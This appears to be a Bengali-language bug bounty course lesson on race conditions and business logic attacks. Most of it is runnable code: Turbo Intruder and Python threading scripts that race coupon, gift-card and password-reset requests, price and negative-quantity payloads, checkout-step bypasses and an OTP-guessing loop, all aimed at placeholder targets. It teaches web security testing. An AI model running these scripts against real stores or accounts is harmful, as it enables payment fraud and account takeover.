# ক্লাস ১৭: Race Conditions & Business Logic — Limit Bypass, Payment Manipulation, State Abuse 🏁

> **লেভেল:** Advanced | **সময়:** ৭ ঘণ্টা | **পূর্বশর্ত:** HTTP basics, Burp Suite, web app testing

---

## 🎯 এই ক্লাসে যা শিখব

- Race condition কী এবং কেন হয়
- TOCTOU (Time-of-Check to Time-of-Use) attacks
- Burp Suite Turbo Intruder দিয়ে race condition exploit
- Limit-once coupon bypass
- Free money / double-spend attacks
- Negative quantity exploits
- Workflow bypass (state machine attacks)
- Password reset race condition
- Real bug bounty examples

---

## 🧠 Race Condition Theory

```
RACE CONDITION = Multiple requests processed simultaneously
                 violating assumed sequential execution

Classic TOCTOU:
1. Server checks:  "Does user have enough credits?" → YES
2. Server acts:    "Deduct credits and complete purchase"

Attack: Send 100 simultaneous requests at step 1!
→ All 100 pass the check (all see same initial balance)
→ All 100 complete the purchase
→ Result: 1 balance check → 100 purchases!

Real-world impact:
• Buy items for free (negative price exploit)
• Redeem coupon multiple times
• Withdraw more money than you have
• Create multiple accounts with same email
• Bypass one-time password reset
• Skip required workflow steps
```

---

## 🏃 Turbo Intruder Race Condition

```python
# ═══════════════════════════════════════════════
# TURBO INTRUDER — Burp Extension for race conditions
# Install: Extensions → BApp Store → Turbo Intruder
# ═══════════════════════════════════════════════

# ─────────────────────────────────────────────
# Script 1: Classic race condition (coupon bypass)
# ─────────────────────────────────────────────
# Right-click request → Extensions → Send to Turbo Intruder

def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=30,   # High concurrency!
                           requestsPerConnection=100,
                           pipeline=True)              # HTTP pipelining!

    # Send 50 simultaneous requests:
    for i in range(50):
        engine.queue(target.req, pauseTime=0, label=str(i))

def handleResponse(req, interesting):
    # Look for successful responses:
    if "Coupon applied" in req.response or req.status == 200:
        table.add(req)

# ─────────────────────────────────────────────
# Script 2: Last-frame sync (most reliable!)
# ─────────────────────────────────────────────
# Problem: packets arrive out of order (different timing)
# Solution: Send all in ONE TCP segment (last-byte sync)!

def queueRequests(target, wordlists):
    engine = RequestEngine(
        endpoint=target.endpoint,
        concurrentConnections=1,
        requestsPerConnection=50,  # All in same TCP connection!
        pipeline=True
    )

    # Gate: hold all requests, release simultaneously:
    engine.queue(target.req, gate='race1')
    engine.queue(target.req, gate='race1')
    engine.queue(target.req, gate='race1')
    engine.queue(target.req, gate='race1')
    engine.queue(target.req, gate='race1')

    # Release all at once:
    engine.openGate('race1')

def handleResponse(req, interesting):
    if req.status == 200:
        table.add(req)
```

---

## 💳 Payment & E-commerce Exploits

```python
# ═══════════════════════════════════════════════
# REAL-WORLD BUSINESS LOGIC ATTACKS
# ═══════════════════════════════════════════════

import requests
import threading
import time

BASE_URL = "https://shop.target.com"
SESSION_COOKIES = {"session": "YOUR_SESSION_COOKIE"}

# ─────────────────────────────────────────────
# Attack 1: Coupon code race condition
# ─────────────────────────────────────────────
def apply_coupon(coupon_code, results, index):
    response = requests.post(
        f"{BASE_URL}/apply-coupon",
        json={"code": coupon_code},
        cookies=SESSION_COOKIES
    )
    results[index] = {
        "status": response.status_code,
        "body": response.text[:200]
    }

def race_coupon(coupon_code, num_threads=20):
    results = [None] * num_threads
    threads = []

    # Create all threads first (minimize timing gap):
    for i in range(num_threads):
        t = threading.Thread(target=apply_coupon, args=(coupon_code, results, i))
        threads.append(t)

    # Start ALL threads simultaneously:
    for t in threads:
        t.start()

    for t in threads:
        t.join()

    # Count successes:
    successes = sum(1 for r in results if r and "success" in r["body"].lower())
    print(f"[*] Coupon '{coupon_code}' applied {successes}/{num_threads} times!")
    for i, r in enumerate(results):
        if r: print(f"  [{i}] {r['status']}: {r['body'][:100]}")

race_coupon("DISCOUNT20", num_threads=30)

# ─────────────────────────────────────────────
# Attack 2: Gift card double-spend
# ─────────────────────────────────────────────
def redeem_gift_card(card_number, results, index):
    response = requests.post(
        f"{BASE_URL}/redeem-giftcard",
        json={"card": card_number, "amount": 100},
        cookies=SESSION_COOKIES
    )
    results[index] = response.json()

def double_spend_giftcard(card_number):
    results = [None] * 10
    threads = [
        threading.Thread(target=redeem_gift_card, args=(card_number, results, i))
        for i in range(10)
    ]
    for t in threads: t.start()
    for t in threads: t.join()

    total = sum(r.get("credited", 0) for r in results if r)
    print(f"[*] Total credited: ${total} (should be $100 max!)")

# ─────────────────────────────────────────────
# Attack 3: Negative quantity / price manipulation
# ─────────────────────────────────────────────
def test_negative_quantity():
    payloads = [
        {"quantity": -1, "product_id": 123},       # Negative qty
        {"quantity": 0, "product_id": 123},         # Zero qty
        {"quantity": 99999, "product_id": 123},     # Overflow qty
        {"price": 0.01, "product_id": 123},         # Modified price
        {"price": -100, "product_id": 123},         # Negative price → credit!
        {"discount": 110, "product_id": 123},       # 110% discount
    ]

    for payload in payloads:
        r = requests.post(
            f"{BASE_URL}/cart/add",
            json=payload,
            cookies=SESSION_COOKIES
        )
        print(f"[*] Payload: {payload}")
        print(f"    Response: {r.status_code} → {r.text[:150]}")
        print()

test_negative_quantity()
```

---

## 🔄 Workflow / State Machine Bypass

```python
# ═══════════════════════════════════════════════
# STATE MACHINE ATTACKS
# Bypass required workflow steps
# ═══════════════════════════════════════════════

# Example workflow:
# Step 1: Select items
# Step 2: Enter shipping address
# Step 3: Choose payment method
# Step 4: Confirm order

# Attack: Skip step 2 & 3, go directly to step 4!

import requests

session = requests.Session()
session.cookies.set("session", "YOUR_SESSION_TOKEN")

BASE = "https://shop.target.com"

# Normal flow:
# r1 = session.post(f"{BASE}/checkout/address", json={...})
# r2 = session.post(f"{BASE}/checkout/payment", json={...})
# r3 = session.post(f"{BASE}/checkout/confirm", json={...})

# Bypass: skip address + payment, go straight to confirm!
print("[*] Testing workflow bypass...")
r = session.post(
    f"{BASE}/checkout/confirm",
    json={
        "order_id": 12345,
        "skip_address": True,
        "skip_payment": True
    }
)
print(f"Direct confirm: {r.status_code}")
print(r.text[:300])

# ─────────────────────────────────────────────
# Common state bypass patterns:
# ─────────────────────────────────────────────

# 1. Step parameter manipulation:
# POST /checkout?step=4  (skip steps 1-3)

# 2. Referrer-based access control:
# Server checks: "Did you come from /checkout/step3?"
# Add: Referer: https://shop.target.com/checkout/step3
session.headers["Referer"] = f"{BASE}/checkout/payment"
r = session.post(f"{BASE}/checkout/confirm", json={"order_id": 12345})
print(f"With Referer: {r.status_code}")

# 3. Parameter pollution:
# POST /checkout step=1&step=4 (try to confuse parser)
session.post(f"{BASE}/checkout",
    data="step=1&step=4&amount=0",
    headers={"Content-Type": "application/x-www-form-urlencoded"})

# 4. JWT/token order manipulation:
# Generate token for step 1, reuse it in step 4 request

# ─────────────────────────────────────────────
# Real Bug Bounty Example: Shopify 2019
# ─────────────────────────────────────────────
# Race condition in discount application:
# 1. Add item to cart ($100)
# 2. Apply 100% discount coupon
# 3. Simultaneously send checkout request 50 times
# 4. Some requests complete before coupon validation
# → Get item for free!
# Bug Bounty: $15,000
```

---

## 🔐 Password Reset Race Condition

```python
# ═══════════════════════════════════════════════
# PASSWORD RESET TOKEN RACE CONDITION
# ═══════════════════════════════════════════════

import requests
import threading

BASE = "https://target.com"

# Scenario: Password reset token is single-use
# Race condition: use it multiple times simultaneously!

reset_token = "abc123resettoken"  # Token from email

def use_reset_token(new_password, results, index):
    r = requests.post(
        f"{BASE}/reset-password",
        json={
            "token": reset_token,
            "password": new_password,
            "confirm": new_password
        }
    )
    results[index] = (r.status_code, r.text[:100])

# Try using same token to reset to different passwords simultaneously:
# (if race works, last write wins → we know which password sticks)
results = [None] * 5
threads = [
    threading.Thread(target=use_reset_token, args=(f"NewPass{i}!", results, i))
    for i in range(5)
]
for t in threads: t.start()
for t in threads: t.join()

for i, r in enumerate(results):
    if r: print(f"  Thread {i}: {r[0]} → {r[1]}")

# ─────────────────────────────────────────────
# OTP Bypass: Predictable tokens
# ─────────────────────────────────────────────
import time
import hashlib

# Some apps generate OTP with: md5(timestamp + email)
def predict_otp(email, timestamp):
    return hashlib.md5(f"{timestamp}{email}".encode()).hexdigest()[:6]

# Try current time ± 60 seconds:
email = "victim@example.com"
now = int(time.time())
for t in range(now - 60, now + 60):
    otp = predict_otp(email, t)
    print(f"t={t} → OTP: {otp}")
```

---

## 🛒 Advanced Business Logic Tests

```python
# ═══════════════════════════════════════════════
# BUSINESS LOGIC TEST CHECKLIST
# ═══════════════════════════════════════════════

tests = {
    "Negative values": [
        "quantity: -1",
        "price: -100",
        "discount: 110%",
        "tip: -50 (steal from merchant)",
    ],
    "Overflow": [
        "quantity: 2147483648 (INT_MAX overflow)",
        "quantity: 18446744073709551615 (UINT64 overflow)",
    ],
    "Free items": [
        "Apply 100% voucher then race checkout",
        "Delete item after checkout but before payment",
        "Currency arbitrage (buy in USD, refund in EUR)",
    ],
    "Account limits": [
        "Create multiple accounts with same email (+1 trick)",
        "Same username different case (admin vs Admin)",
        "Unicode normalization (café = cafe)",
    ],
    "Coupon abuse": [
        "Race condition: apply same coupon 50x",
        "Apply expired coupon (bypass expiry check)",
        "Stack multiple single-use coupons",
        "Share coupon between accounts",
    ],
    "Workflow bypass": [
        "Skip payment step",
        "Access order confirmation before payment",
        "Reuse payment token",
        "IDOR: access others' orders",
    ],
    "Price manipulation": [
        "Modify price in request body",
        "Modify Currency parameter",
        "API calls before price is set",
    ]
}

# Burp Suite Intruder payload for quantity fuzzing:
quantities = [
    "-1", "0", "1", "100", "999999",
    "2147483647", "2147483648", "-2147483648",
    "9.99", "-9.99", "0.001",
    "null", "undefined", "NaN", "Infinity",
    "1e10", "1E308", "0x1", "0b1"
]
```

---

## ✅ চেকলিস্ট

- [ ] Turbo Intruder দিয়ে race condition test করেছি
- [ ] Last-frame sync technique বুঝেছি ও ব্যবহার করেছি
- [ ] Negative quantity দিয়ে cart manipulation চেষ্টা করেছি
- [ ] একটি workflow bypass scenario test করেছি
- [ ] Password reset token race test করেছি
- [ ] Coupon code simultaneous apply করেছি
- [ ] Business logic test checklist দিয়ে একটি target audit করেছি
